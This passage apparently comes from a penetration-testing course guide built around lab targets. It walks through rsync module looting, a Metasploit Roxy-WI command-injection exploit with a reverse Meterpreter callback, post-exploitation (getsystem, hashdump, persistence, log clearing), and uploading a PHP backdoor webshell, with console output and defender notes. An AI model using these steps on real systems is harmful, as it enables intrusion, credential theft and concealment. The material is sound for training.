[-] 192.210.62.3:873 - does not appear to be rsync
```

The module's negotiation check did not match this daemon's handshake, so it
gave up. The command-line client did not. This is the lesson of the block:
MSF is a convenience, not a requirement. When a module reports "does not
appear to be" something that plainly is, drop to the native tool.

Now pull the module down:

```text
root@INE:~# mkdir -p /tmp/loot && rsync -av \
    target1.ine.local::backupwscohen/ /tmp/loot/
receiving incremental file list
./
TPSData.txt
office_staff.vhd
pii_data.xlsx

sent 84 bytes  received 339 bytes  846.00 bytes/sec
total size is 84  speedup is 0.20
```

Part by part:

- `-a` is archive mode: recurse, keep permissions, keep timestamps.
- `-v` is verbose, which is why every file is listed.
- `target1.ine.local::backupwscohen/` is the module, with a trailing slash
  meaning "the contents of", not "the directory itself".
- `/tmp/loot/` is the local destination.
- `sent 84 bytes received 339 bytes` is the transfer accounting. The
  `speedup is 0.20` looks wrong until you do the arithmetic: 84 divided by
  (84 + 339) is about 0.20. The speedup is the ratio of useful bytes to
  total bytes, and on a tiny transfer the protocol overhead dominates.

Then read the files:

```text
root@INE:/tmp/loot# cat TPSData.txt
Sample data for TPS

root@INE:/tmp/loot# cat pii_data.xlsx
FLAG2_9c2d6d91025d4c519ebba9ec50f46b2b
```

`TPSData.txt` is a decoy. `pii_data.xlsx` is not really a spreadsheet; it is
a text file with the flag inside. That is flag 2. The file names are the
hint: `pii_data` says personal data, and personal data is what an assessor
is looking for.

**Useful variations:**

- `rsync host::module` without the trailing slash lists the module's
  contents without copying.
- `rsync -av --list-only host::module/` lists names and sizes only.
- `rsync -av host::module/file.txt .` pulls one file.
- `nmap -p 873 --script rsync-list-modules <target>` does the same listing
  with an Nmap script.

**Common mistakes and fixes:**

- Using one colon instead of two. Fix: `host::module` is the daemon,
  `host:module` is rsync over SSH. They are different protocols.
- Concluding the service is not rsync because the MSF module says so. Fix:
  read the banner with netcat. The banner is the ground truth.
- Forgetting the trailing slash on the source. Fix: with the slash you copy
  the contents, without it you copy the directory.
- Reading `speedup is 0.20` as an error. Fix: it is a ratio, not a
  percentage of success.

**Worked example.** A full-port scan shows only 873. `nc` gives the rsync
banner. `rsync target1.ine.local::` lists one module whose comment is flag
1. You pull the module into `/tmp/loot`, read the three files, and the
spreadsheet-looking one contains flag 2. The MSF module failed on the same
host, which is why you keep a native client in your toolkit.

**Lab question angle:** "Which port does rsync use?" Answer: 873. "What does
the double colon mean?" Answer: connect to the rsync daemon directly, not
over SSH. "Where was flag 1?" Answer: in the module's comment field, shown
by the module listing.

**Why it works and how defenders stop it:** rsync daemons publish module
names before authentication, and many administrators leave modules
readable. Defenders bind the daemon to localhost, require a `secrets file`,
and never put anything sensitive in a module comment. A comment field is
public metadata.

**Memory aid:** double colon, module list, flag in the comment.

### 3.6 Skill Check CTF 2, Part 2: Roxy-WI and the Cron Flag

**In one line:** Roxy-WI exposes a command execution flaw, and the only
thing standing between you and the shell is an `LHOST` set to loopback.

**Theory in simple words.** Roxy-WI is a web interface for managing HAProxy,
Nginx, and Apache. It has a history of command injection in its
configuration handlers. The MSF module `exploit/linux/http/roxy_wi_exec`
targets that flaw: it sends a request that makes the application run a
command, and the command starts your payload.

The second target runs it on ports 80 and 443 behind Apache 2.4.52 on
Ubuntu. The TLS certificate names `*.roxy-wi.org`, which confirms the
product before you send a single exploit request.

Analogy: a control panel that lets you edit a server's configuration. If the
panel pastes your text into a shell command, the panel is the vulnerability,
not the servers it manages.

**How it works:**

1. A scan shows 80 and 443 with the title `Roxy-WI`.
2. A directory scan finds `/app/`, `/configs/`, `/inc/`, `/log/`, and
   `/api/`.
3. The login page lives at `/app/login.py`.
4. `use exploit/linux/http/roxy_wi_exec` loads the module.
5. `run` performs an automatic check, confirms the target is vulnerable,
   and fires the exploit.
6. With `LHOST` at `127.0.0.1`, the check passes and no session arrives,
   because the target cannot reach your loopback.
7. With `LHOST` set to your real address, the session opens.
8. You read the flag from the filesystem, then find the fourth flag in a
   cron job.

**Hands-on: the scan, the failed run, the fixed run.**

The service scan:

```text
PORT    STATE SERVICE VERSION
80/tcp  open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Roxy-WI
443/tcp open  ssl/http Apache httpd 2.4.52
| ssl-cert: Subject: commonName=*.roxy-wi.org
|_http-title: Roxy-WI
```

The directory scan:

```text
| http-enum:
|   /log/: Logs
|   /.gitignore: Revision control ignore file
|   /api/: Potentially interesting directory w/ listing
|   /app/: Potentially interesting directory w/ listing
|   /configs/: Potentially interesting directory w/ listing
|_  /inc/: Potentially interesting directory w/ listing
```

`http-enum` matches known paths against a wordlist. The interesting result
is `/app/`, because the login page sits under it. A directory with listing
enabled is also a finding in its own right: `/configs/` and `/log/` should
not be browsable.

The login page at `https://target2.ine.local/app/login.py` has three fields:
Login, Password, and a Login button. You do not need to log in. The module
exploits the application before authentication.

The first run, with the wrong `LHOST`:

```text
msf6 exploit(linux/http/roxy_wi_exec) > run

[!] You are binding to a loopback address by setting LHOST to 127.0.0.1.
[*] Started reverse TCP handler on 127.0.0.1:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[*] Checking if 192.210.62.4:443 is vulnerable!
[*] 192.210.62.4:443 is vulnerable!
[+] The target is vulnerable. The device responded to exploitation
    with a 200 OK and test command successfully executed.
[*] Exploiting...
[*] Exploit completed, but no session was created.
```

How to read it:

- The `[!]` line is a warning, not an error. MSF noticed that `LHOST` is a
  loopback address and told you the payload will call back to an address
  that only exists on your own machine.
- `Running automatic check` means the module tested the target before
  firing. `AutoCheck false` turns that off.
- `is vulnerable!` and the `[+]` line are the check result. The test command
  ran and the device answered 200 OK. The flaw is real.
- `Exploit completed, but no session was created` is the consequence. The
  exploit worked. The payload ran. The callback went to 127.0.0.1, which on
  the target means the target itself. Nothing was listening there.

The fix is one option:

```text
msf6 exploit(linux/http/roxy_wi_exec) > set LHOST 192.210.62.2
msf6 exploit(linux/http/roxy_wi_exec) > run

[*] Started reverse TCP handler on 192.210.62.2:4444
[*] 192.210.62.4:443 is vulnerable!
[+] The target is vulnerable.
[*] Exploiting...
[*] Sending stage (24772 bytes) to 192.210.62.4
[*] Meterpreter session 1 opened (192.210.62.2:4444 -> 192.210.62.4:48704)
```

The stage is 24772 bytes, which is small because it is a Linux Meterpreter
stage. The session is yours.

Then read the filesystem:

```text
meterpreter > cd /
meterpreter > ls
...
100644/rw-r--r--  39    fil   2026-11-20 19:13:36 +0530  flag.txt
...
meterpreter > cat flag.txt
FLAG3_a274248e13434ef8984d8a39c2b424cc
```

`cd` with no argument prints its usage, which is why the capture shows
`Usage: cd directory` before the real `cd /`. The `ls` output is long; the
one line that matters is `flag.txt`, 39 bytes, in the root directory. That
is flag 3.

The fourth flag is not a file you would find by browsing. The brief says
automated tasks can leave clues, so you look at scheduled jobs:

```text
cd cron.d
ls
e2scrub_all
www-data-cron
cat www-data-cron
* * * * * www-data echo "FLAG4_4e99f977c136456dbe675c3c24a5835c"
```

`/etc/cron.d` holds system cron jobs. `www-data-cron` is a custom job that
runs every minute as the web user and echoes the flag. The capture also
shows a failed `cd www-data-cron`, because it is a file, not a directory.
That is flag 4.

**Useful variations:**

- `set AutoCheck false` to skip the check when you already know the target
  is vulnerable and want to save a request.
- `set RPORT 80` to use the plain HTTP port instead of 443.
- `set TARGETURI /app/` when the application is installed under a different
  path.
- `set VHOST roxy-wi.example.com` when the server routes by host header.

**Common mistakes and fixes:**

- Leaving `LHOST` at `127.0.0.1`. Fix: set it to the address on the
  interface that faces the target. The `[!]` warning exists for this reason.
- Reading "Exploit completed, but no session was created" as "the target is
  patched". Fix: the check said vulnerable. The problem is the callback
  address or a firewall.
- Hunting for the last flag in files. Fix: read the brief. It points at
  scheduled jobs and running processes.
- Treating `/log/` and `/configs/` as noise. Fix: they are findings. Write
  them down even if they do not lead to a flag.

**Worked example.** You scan target2, see Roxy-WI on 80 and 443, and run the
module. The check passes and no session arrives. You notice the `[!]`
loopback warning, set `LHOST` to 192.210.62.2, and the session opens. You
read `/flag.txt` for flag 3, then read `/etc/cron.d/www-data-cron` for flag
4. The whole chain is one option away from working the first time.

**Lab question angle:** "Why did the first exploit run fail?" Answer:
`LHOST` was 127.0.0.1, so the payload called back to the target itself.
"Which directory holds the cron job?" Answer: `/etc/cron.d`. "What does the
`[+]` check line prove?" Answer: the target executed a test command and
answered 200 OK.

**Why it works and how defenders stop it:** the application passes
user-controlled values into a shell command. The fix is to avoid the shell
entirely and validate the input against an allowlist. Defenders put the
management interface behind a VPN, remove directory listings, and never
expose a control panel to the internet.

**Memory aid:** the check proves the flaw, the `LHOST` proves the callback.

### 3.7 Post Exploitation: The Phase After the Shell

**In one line:** post exploitation is everything you do after the first
shell, and it has six jobs: enumerate, escalate, dump, persist, pivot, and
clear.

**Theory in simple words.** Post exploitation refers to the actions
performed on the target system after initial access has been obtained. The
course lists six techniques:

- Local enumeration
- Privilege escalation
- Dumping hashes
- Establishing persistence
- Clearing your tracks
- Pivoting

The phase diagram on page 14 puts post exploitation at the end of a column:
Information Gathering, Enumeration, Exploitation, Post Exploitation. The
post exploitation box branches into Privilege Escalation, Maintaining
Persistent Access, and Clearing Tracks.

Analogy: getting into the building is exploitation. Post exploitation is
finding out which rooms you can open, copying the master key, fitting a door
that only you can use, and wiping the visitor log.

**How it works:**

1. You land a session. The first job is to describe it: who am I, what
   system is this, what can this account do.
2. You enumerate. Users, groups, patches, applications, shares, network
   configuration, and anything that looks like a credential.
3. You escalate. The account you landed as is rarely the account you need.
4. You dump credentials. Hashes and plaintext passwords extend your reach to
   other hosts.
5. You persist. Access that dies at reboot is not access.
6. You pivot. The compromised host is a door into networks you cannot route
   to.
7. You clear tracks. Event logs, files you dropped, and accounts you added.

The order is not fixed. If enumeration finds a credential, you may dump
before you escalate. If the host has two network cards, you may pivot before
you persist. What is fixed is that each step depends on evidence from the
one before it.

**Hands-on: the first five minutes on any new session.**

Every command below was introduced in block 3.1. The point here is the
sequence, not the syntax.

```text
msf5 > sessions

Active sessions
===============

  Id  Name  Type         Information
  --  ----  ----         -----------
  1         meterpreter  x86/linux uid=0, gid=0, euid=0
```

```text
msf5 > sessions 1
meterpreter > sysinfo
meterpreter > getuid
```

`sysinfo` gives you the computer name, the OS and build, the architecture,
the domain, and the logged-on user count. `getuid` gives you the account the
session runs as. Those two answers decide everything that follows: which
privilege escalation path is possible, which credential store exists, and
which persistence mechanism will survive a reboot.

The six techniques and the module family that serves each one:

| Technique | Module family | Covered in |
|---|---|---|
| Local enumeration | `post/*/gather/*` | 3.11, 3.28 |
| Privilege escalation | `exploit/*/local/*` | 3.14, 3.30 |
| Dumping hashes | Kiwi, `post/*/gather/hashdump` | 3.19, 3.31 |
| Persistence | `*/*/local/*persistence*` | 3.22, 3.33 |
| Clearing tracks | `clearev` | 3.25 |
| Pivoting | `autoroute`, `portfwd` | 3.26, 3.27 |

That table is the map for the rest of the module. Every block from 3.8
onward is one row of it, expanded.

**Useful variations:**

- `sessions -l` lists active sessions only, without the banner.
- `sessions -v` adds verbose detail, including the payload and the target.
- `sessions -x` shows extended information in the table.
- `sessions -k 2` kills session 2 when you are done with it.

**Common mistakes and fixes:**

- Starting with an exploit against a second host before you understand the
  first. Fix: enumerate the host you are on. It usually holds the
  credentials for the next one.
- Escalating before enumerating. Fix: `getsystem` is not the only path, and
  enumeration often finds a service or a scheduled task that escalates for
  free.
- Persisting before you have a stable session. Fix: migrate first. A
  persistence mechanism that points at a dead process is worse than none.
- Skipping the cleanup step. Fix: it is part of the engagement. Clear what
  you added, and write down what you cleared.

**Worked example.** You land a Meterpreter session as `www-data`. `sysinfo`
says Debian 9.5, x64. `getuid` says `uid=33`. Enumeration finds a writable
cron directory and a database config with a password. The password is for a
local admin, which gives you root. As root you dump `/etc/shadow`, add an
SSH key, and then clear the shell history you created. Each step used the
output of the one before it.

**Lab question angle:** "What are the six post exploitation techniques?"
Answer: local enumeration, privilege escalation, dumping hashes,
establishing persistence, clearing your tracks, and pivoting. "Which phase
comes after exploitation?" Answer: post exploitation.

**Why it works and how defenders stop it:** post exploitation works because
a single compromised account is rarely isolated. It has files, tokens,
cached credentials, and network reach. Defenders break the chain by
segmenting networks, removing cached credentials, limiting local admin
rights, and alerting on the tools that post exploitation depends on.

**Memory aid:** enumerate, escalate, dump, persist, pivot, clear.

### 3.8 Meterpreter: The Payload and the Session

**In one line:** Meterpreter is a payload that runs in memory on the target
and gives you a command interpreter with its own commands, not a shell on
the target's disk.

**Theory in simple words.** Meterpreter stands for Meta-Interpreter. It is
an advanced multi-functional payload that operates through DLL injection
and executes in memory on the target system, which is what makes it
difficult to detect: after it starts, there is no file on disk for antivirus
to scan. It communicates over the stager socket that delivered it and gives
you an interactive command interpreter for system commands, file system
navigation, keylogging, and much more. It can also load custom scripts and
plugins at runtime, which is how extensions like Kiwi and Incognito work.

MSF ships several Meterpreter payloads, and you pick one based on the target
environment and the OS architecture. The naming tells you both:
`windows/x64/meterpreter/reverse_tcp` is a 64-bit Windows staged payload
that calls back over TCP. `linux/x86/meterpreter/reverse_tcp` is the 32-bit
Linux equivalent.

Analogy: a shell is a phone call to the target's own command interpreter.
Meterpreter is a small agent you install inside a running process, with its
own vocabulary, that answers to you directly.

**How it works:**

1. A stager runs on the target and opens a connection back to your handler.
2. The handler sends the Meterpreter stage over that connection.
3. The stage injects itself into a process and runs in memory.
4. The session appears in `sessions` with a type of `meterpreter`.
5. You interact with it by ID. Every command is sent over the existing
   socket, so the target opens no new port.
6. Extensions load on demand: `load kiwi`, `load incognito`, `load
   powershell`.

**Hands-on: read the session table and the sessions command.**

The capture on page 15 shows one session and the full help for the command
that manages it:

```text
msf5 exploit(unix/webapp/xoda_file_upload) > sessions

Active sessions
===============

  Id  Name  Type         Information                       Connection
  --  ----  ----         -----------                       ----------
  1         meterpreter  php/linux www-data (33) @ victim-1
                         192.3.56.2:4444 -> 192.3.56.3:36462
```

Part by part:

- `Id` is the number you pass to `sessions <id>`. It is not stable across
  restarts.
- `Name` is empty until you set one with `sessions -n`.
- `Type` is `meterpreter`, `shell`, or another session type. This column
  decides which commands will work.
- `Information` packs the payload platform, the user, the user ID, and the
  hostname. `php/linux www-data (33) @ victim-1` means a PHP payload on
  Linux, running as `www-data` with uid 33, on host `victim-1`.
- `Connection` shows the direction. `192.3.56.2:4444 -> 192.3.56.3:36462`
  is your listener on the left and the target's ephemeral port on the right.

The `sessions` command has more options than most people use. The full list
from the capture, with what each one is for:

| Option | What it does | When you use it |
|---|---|---|
| `-l` | List all active sessions | After every exploit |
| `-i <id>` | Interact with a session | To type commands in it |
| `-u <id>` | Upgrade a shell to Meterpreter | After a command shell |
| `-n <id> <name>` | Name or rename a session | On a multi-host job |
| `-k <id>` | Terminate sessions by ID or range | Cleanup |
| `-K` | Terminate all sessions | End of engagement |
| `-c <opt>` | Run a command on one session or all | Quick sweep |
| `-C <opt>` | Run a Meterpreter command on a session | Same, Meterpreter only |
| `-s <opt>` | Run a script or module on a session | Post module by ID |
| `-S <opt>` | Row search filter | Find one session in a crowd |
| `-v` | Verbose session list | See payload and target detail |
| `-x` | Extended session table | More columns |
| `-d` | List inactive sessions | Find a session that died |
| `-t <opt>` | Set a response timeout, default 15 | Slow links |
| `-q` | Quiet mode | Scripting |
| `-h` | Help banner | When you forget an option |

The two that matter most in this module are `-i` and `-u`. `-i` is how you
get a prompt. `-u` is how you turn a shell into something that can run the
post exploitation modules.

**Useful variations:**

- `sessions -n victim-1 -i 1` names the session and interacts in one step.
  Block 3.26 uses this.
- `sessions -c "getuid" -i 1,3-5` runs one command across several sessions.
- `sessions -k 1-2,5` kills a set of sessions by range and list.

**Common mistakes and fixes:**

- Typing `sessions 1` when you meant `sessions -i 1`. Fix: both work in
  current builds, but `-i` is the documented form and the one to memorise.
- Expecting shell commands to work in Meterpreter. Fix: Meterpreter has its
  own command set. `cat` works, `type` does not. Use `shell` to drop into a
  real command shell when you need one.
- Losing track of session numbers after several exploits. Fix: name them
  with `-n` as soon as they open.
- Reading `Type: shell` and trying `hashdump`. Fix: `hashdump` is a
  Meterpreter command. Upgrade the shell first.

**Worked example.** You exploit a PHP file upload and get session 1 as
`www-data`. `sessions` shows the type is `meterpreter`, so the full command
set is available. You rename it with `sessions -n victim-1 -i 1`, run
`sysinfo` and `getuid`, and then `load kiwi` to see whether the extension
loads on this platform. It does not, because Kiwi is Windows only, and the
`Information` column told you the platform before you tried.

**Lab question angle:** "What does the `Information` column contain?"
Answer: the payload platform, the user and uid, and the hostname. "Which
option upgrades a shell?" Answer: `-u`. "Where does Meterpreter run?"
Answer: in memory, injected into a process, not as a file on disk.

**Why it works and how defenders stop it:** Meterpreter injects into a
legitimate process and speaks over an existing outbound connection, so there
is no new listening port and no obvious file. Defenders catch it with
memory scanning, behaviour rules on process injection, and network detection
of the Meterpreter handshake. The arms race is why payload encryption and
custom profiles exist.

**Memory aid:** Meterpreter is an agent in memory, not a shell on disk.

### 3.9 Meterpreter File System, Search, and Transfer

**In one line:** Meterpreter has its own file commands, and the ones you
need most are `cat`, `download`, `upload`, `search`, and `checksum`.

**Theory in simple words.** A Meterpreter session has two file systems in
view at once: the target's and your own. Commands without a prefix act on
the target. Commands with an `l` prefix act on your local machine. That is
the whole naming rule: `ls` lists the target, `lls` lists your machine, `cd`
moves on the target, `lcd` moves on your machine, `pwd` prints the target
directory, `lpwd` prints yours.

Analogy: two windows open on one desk. The left window is the target, the
right is your laptop. The `l` prefix means "the right window".

**How it works:**

1. `cat` reads a file on the target and prints it.
2. `edit` opens a file in a local editor and writes it back to the target.
3. `download` copies a target file to your machine.
4. `upload` copies a local file to the target's current directory.
5. `checksum` hashes a target file so you can compare it with a known copy.
6. `getenv` reads one environment variable.
7. `search` walks the target's file system for a name pattern.
8. `lcd`, `lls`, and `lpwd` control the local side.

**Hands-on: read, verify, move, and find.**

Reading a file and opening the editor:

```text
meterpreter > cat flag1
5c50a439f040922188a22f88cecc5277
meterpreter > edit flag1
```

`cat` is the fastest way to read a small file. `edit` opens the file in your
local editor, and when you save and quit, Meterpreter writes the changed
content back to the target. That is how you modify a configuration file or a
web shell without uploading a new one. The capture ends before the editor
opens, so the editor itself is not shown.

Downloading a file:

```text
meterpreter > download flag5.zip
[*] Downloading: flag5.zip -> flag5.zip
[*] Downloaded 208.00 B of 208.00 B (100.0%): flag5.zip -> flag5.zip
[*] download : flag5.zip -> flag5.zip
```

The three lines are start, progress, and completion. The arrow shows the
direction: target file on the left, local file on the right. The local file
lands in the directory you started `msfconsole` from, unless you change it
with `lcd`.

Verifying a file you already know:

```text
meterpreter > checksum md5 /bin/bash
164ebd6889588da166a52ca0d57b9004  /bin/bash
```

`checksum` takes an algorithm and a path. The output is the hash and the
path. This is how you prove a binary has not been replaced, or match a
target binary against a known-good copy from another system.

Reading the environment:

```text
meterpreter > getenv PATH

Environment Variables
=====================

Variable  Value
--------  -----
PATH      /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

`getenv` with no argument lists everything; with a name it prints one
variable. `PATH` tells you which directories the target searches for
commands, which is where a writable directory becomes a privilege
escalation path.

Searching the file system:

```text
meterpreter > search -d /usr/bin -f *backdoor*
Found 1 result...
	/usr/bin\backdoor (66 bytes)
meterpreter > search -f *.jpg
No files matching your search were found.
meterpreter > search -f *.php
Found 5 results...
	.\config.php (1284 bytes)
	.\functions.php (40563 bytes)
	.\index.php (57739 bytes)
	.\phpinfo.php (19 bytes)
	.\zipstream.php (18850 bytes)
```

Part by part:

- `-d` sets the directory to search. Without it, the search starts at the
  current directory.
- `-f` is the file name pattern. Wildcards are allowed.
- The results show a path and a size. `.\config.php` means the file is in
  the current directory, which is the web root in this capture.
- `No files matching your search were found` is a valid result. It tells you
  the pattern is not there, which is information.

The backslash in `/usr/bin\backdoor` is a Meterpreter display quirk on
Linux. The file is `/usr/bin/backdoor`.

Working with the local side:

```text
meterpreter > lcd /root/Desktop/tools
meterpreter > pwd
/app
meterpreter > lls

Listing Local: /root/Desktop/tools
...
40755/rwxr-xr-x   4096  dir   ...  LinEnum
40755/rwxr-xr-x   4096  dir   ...  UACME
40755/rwxr-xr-x   4096  dir   ...  firepwd
...
```

`lcd` moved your local directory. `pwd` still shows `/app`, the target's
directory, because `pwd` is a target command. `lls` lists the local
directory you just moved to. The listing is your own toolkit: LinEnum,
UACME, firepwd, and the rest. That is the point of `lcd`: put your local
directory on the tools you are about to upload.

Uploading:

```text
meterpreter > upload /usr/share/webshells/php/php-backdoor.php
[*] Uploading  : /usr/share/webshells/php/php-backdoor.php
                 -> php-backdoor.php
[*] Uploaded -1.00 B of 2.73 KiB (-0.04%):
    /usr/share/webshells/php/php-backdoor.php -> php-backdoor.php
[*] Completed  : /usr/share/webshells/php/php-backdoor.php
                 -> php-backdoor.php
```

The upload lands in the target's current directory, which is `/app`, the web
root. That is why the file is immediately reachable over HTTP. The negative
byte count and the negative percentage are a display bug in this Meterpreter
build; the file transferred, and the `Completed` line is the proof.

**Useful variations:**

- `download -r /var/www` copies a directory tree.
- `upload -r tools/ /tmp/` copies a local directory to the target.
- `search -d / -f *.conf` searches the whole file system for config files.
- `cat /etc/passwd` reads a file without leaving the session.
- `lpwd` prints the local directory when you lose track of it.

**Common mistakes and fixes:**

- Uploading without checking `pwd` first. Fix: the file lands in the current
  target directory. If you are in `/`, you just wrote to `/`.
- Confusing `cd` and `lcd`. Fix: the `l` means local. `cd` is the target.
- Reading the negative upload percentage as a failed transfer. Fix: read the
  `Completed` line.
- Searching from `/` on a large disk and waiting. Fix: use `-d` to narrow the
  search to the directory that matters.

**Worked example.** You have a Meterpreter session in a web root. `pwd`
shows `/app`. You `lcd` to your tools directory, `lls` to confirm the
webshell is there, and `upload` it. The file lands in `/app` and is
reachable at `http://target/php-backdoor.php`. Then `search -f *.php` lists
the application's own PHP files, and `config.php` is the one worth reading.

**Lab question angle:** "Which command lists your local directory?"
Answer: `lls`. "Where does `upload` put the file?" Answer: the target's
current working directory. "Which command hashes a remote file?" Answer:
`checksum`.

**Why it works and how defenders stop it:** Meterpreter's file commands use
the privileges of the process it is injected into, so they bypass file-level
controls that apply to other users. Defenders watch for new files in web
roots, monitor process access to sensitive paths, and alert on the
Meterpreter file transfer pattern.

**Memory aid:** no prefix means target, `l` prefix means local.

### 3.10 Upgrading a Shell with sessions -u

**In one line:** `sessions -u <id>` runs the shell-to-Meterpreter upgrade
from the session list, without loading the post module by hand.

**Theory in simple words.** Most service exploits give you a command shell,
not Meterpreter. A command shell is enough to prove access, but it cannot
run `hashdump`, `getsystem`, `migrate`, or any of the post modules that
expect a Meterpreter session. The upgrade replaces the shell with a
Meterpreter session on the same host.

There are two ways to do it. Block 3.1 used the post module
`post/multi/manage/shell_to_meterpreter` with `set SESSION`. This block uses
the shortcut built into the `sessions` command. Both run the same module
underneath.

Analogy: the same lift, one button on the panel instead of a walk to the
machine room.

**How it works:**

1. You have a shell session, for example session 1.
2. `sessions -u 1` tells MSF to run the upgrade module against session 1.
3. MSF starts a handler on the default port, 4433.
4. It uploads a stager to the target through the existing shell.
5. The stager runs, connects back, and receives the Meterpreter stage.
6. A new session appears with a higher ID. The old shell stays open.

**Hands-on: one command, one new session.**

```text
msf5 post(multi/manage/shell_to_meterpreter) > sessions -u 1
[*] Executing 'post/multi/manage/shell_to_meterpreter' on session(s): [1]
[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 192.136.51.2:4433
[*] Sending stage (985320 bytes) to 192.136.51.3
[*] Meterpreter session 3 opened (192.136.51.2:4433 -> 192.136.51.3:34296)
```

How to read it:

- `Executing 'post/multi/manage/shell_to_meterpreter'` names the module the
  shortcut is running. This is the same module from block 3.1.
- `Upgrading session ID: 1` is the source session.
- `Started reverse TCP handler on ...:4433` is the default port. If 4433 is
  taken, the upgrade fails and you need the module form with a different
  `LPORT`.
- `Sending stage (985320 bytes)` is the Linux x86 stage. The size tells you
  the platform.
- `Meterpreter session 3 opened` is the new session. It is 3, not 2, because
  session 2 already existed. The old shell is still session 1.

The session numbering is the part people misread. The upgrade does not
replace session 1. It adds a new session and leaves the shell in place. That
is deliberate: if the upgrade fails, you still have the shell.

**Useful variations:**

- `sessions -u 1,3-5` upgrades several shells in one command.
- `sessions -u 1` then `sessions -k 1` to drop the shell once the
  Meterpreter session is stable.
- The module form, `use post/multi/manage/shell_to_meterpreter`, when you
  need to set `LHOST` or `LPORT` explicitly.

**Common mistakes and fixes:**

- Looking for the new session under the same ID. Fix: the upgrade creates a
  new ID. Read the `Meterpreter session N opened` line.
- Running `sessions -u` on a session that is already Meterpreter. Fix: it
  fails or does nothing useful. Check the `Type` column first.
- Port 4433 already in use by an earlier handler. Fix: use the module form
  and set a free `LPORT`.
- Killing the shell before confirming the new session works. Fix: test
  `sysinfo` in the new session first.

**Worked example.** You exploit Samba and land a command shell as session 1.
You run `sessions -u 1`, the handler starts on 4433, and session 2 opens as
`x86/linux` with `uid=0`. You run `sysinfo` in session 2 to confirm, then
`hashdump` is now a valid command because the session type is Meterpreter.

**Lab question angle:** "Which command upgrades a shell?" Answer:
`sessions -u <id>`. "Which module does it run?" Answer:
`post/multi/manage/shell_to_meterpreter`. "Does the shell session close?"
Answer: no, it stays open and a new session is added.

**Why it works and how defenders stop it:** the upgrade uses the shell you
already have to download and run a stager, so it needs no new vulnerability.
Defenders stop it by detecting the stager download, the new outbound
connection, and the Meterpreter handshake on a port that should not be
carrying it.

**Memory aid:** `-u` upgrades and adds, it does not replace.

### 3.11 Windows Post Exploitation Modules

**In one line:** once you have a Windows session, the `post/windows/gather`
modules answer the eight questions an assessor asks about every host.

**Theory in simple words.** MSF ships post exploitation modules for both
Windows and Linux. The Windows gather set enumerates:

- User privileges
- Logged on users
- Whether the host is a virtual machine
- Installed programs
- Antivirus products
- Computers connected to the domain
- Installed patches
- Shares

Each one is a separate module with a single `SESSION` option, and each one
writes its output to `loot`. That last part matters: the console output
scrolls away, and the loot file is what you attach to the report.

Analogy: a clipboard of eight questions you ask every host you land on. The
answers do not change the exploit. They change what you try next.

**How it works:**

1. Create a workspace so this host's data stays separate.
2. Set `RHOSTS` globally so every module inherits the target.
3. Run `db_nmap` to fill `services` with the open ports.
4. Exploit a service and land a session.
5. Run `getsystem` to try for SYSTEM.
6. Run the gather modules one by one, each with `set SESSION`.
7. Read `loot` to find the files they wrote.

**Hands-on: from workspace to installed applications.**

The setup:

```text
msf5 > workspace -a windows_post
[*] Added workspace: windows_post
[*] Workspace: windows_post

msf5 > setg RHOSTS 10.2.23.169
RHOSTS => 10.2.23.169

msf5 > db_nmap -sV 10.2.23.169
```

`setg` sets a global variable. Every module you load afterwards starts with
`RHOSTS` already filled in, which is why none of the later commands set it
again. `db_nmap` runs Nmap and writes the result into the database.

The scan result:

```text
[*] Nmap: PORT      STATE SERVICE     VERSION
[*] Nmap: 80/tcp    open  http        HttpFileServer httpd 2.3
[*] Nmap: 135/tcp   open  msrpc       Microsoft Windows RPC
[*] Nmap: 139/tcp   open  netbios-ssn Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp open microsoft-ds Microsoft Windows Server 2008 R2 - 2012
[*] Nmap: 3389/tcp  open  ssl/ms-wbt-server?
[*] Nmap: 49152/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49153/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49154/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49155/tcp open  msrpc       Microsoft Windows RPC
```

Port 80 with `HttpFileServer httpd 2.3` is the way in. Ports 135 and 445 are
the RPC and SMB surface. 3389 is RDP, closed to you until you enable it.
The 49152 to 49155 range is the dynamic RPC port range that Windows Server
2008 and 2012 use.

After the HFS exploit, the session is session 1. The first two commands are
the same pair from block 3.7:

```text
meterpreter > getsystem
...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

`getsystem` tries a set of named techniques in order. Technique 1 is named
pipe impersonation: it creates a named pipe, waits for a SYSTEM process to
connect to it, and steals the token that arrives. The `...got system via`
line names the technique that worked, which is worth writing down.

Then the command that should work and does not:

```text
meterpreter > hashdump
[-] priv_passwd_get_sam_hashes: Operation failed:
The parameter is incorrect.
```

`hashdump` reads the local SAM database and prints one line per account. It
needs SYSTEM, and `getuid` just said you are SYSTEM, so the failure is not
about privilege. The usual cause is the process the session is running
inside. If Meterpreter is in a 32-bit process on a 64-bit system, the SAM
read goes through the wrong view of the registry and returns that error. The
fix is to migrate to a 64-bit process, which block 3.17 does before its
successful `hashdump`.

The disk layout:

```text
meterpreter > show_mount

Mounts / Drives
===============

Name  Type   Size (Total)  Size (Free)  Mapped to
----  ----   ------------  -----------  ---------
C:\   fixed  29.66 GiB     8.49 GiB

Total mounts/drives: 1
```

One fixed drive, 29.66 GiB total and 8.49 GiB free. `show_mount` is how you
find a second disk or a mapped network share. A mapped share is a path into
another host.

The migrate module, and its failure:

```text
msf5 exploit(windows/http/rejetto_hfs_exec) >
use post/windows/manage/migrate
msf5 post(windows/manage/migrate) > set SESSION 1
msf5 post(windows/manage/migrate) > run

[*] Running module against WIN-OMCNBKR66MN
[*] Current server process: Explorer.EXE (2212)
[-] Post failed: NoMethodError undefined method `downcase' for nil:NilClass
```

The module options are `KILL`, `NAME`, `PID`, `PPID`, `PPID_NAME`,
`SESSION`, and `SPAWN`. `SPAWN` defaults to `true`, which means "start
notepad.exe and move into it". The error says the code called `downcase` on
nil, which happens when `NAME` is empty and the module tries to compare it.
The practical fix is to skip the module and use the Meterpreter command
directly:

```text
meterpreter > pgrep explorer
2312
meterpreter > migrate 2312
```

`pgrep` finds a process ID by name, and `migrate` moves the session into it.
That pair does the same job with no module and no bug.

Logged-on users:

```text
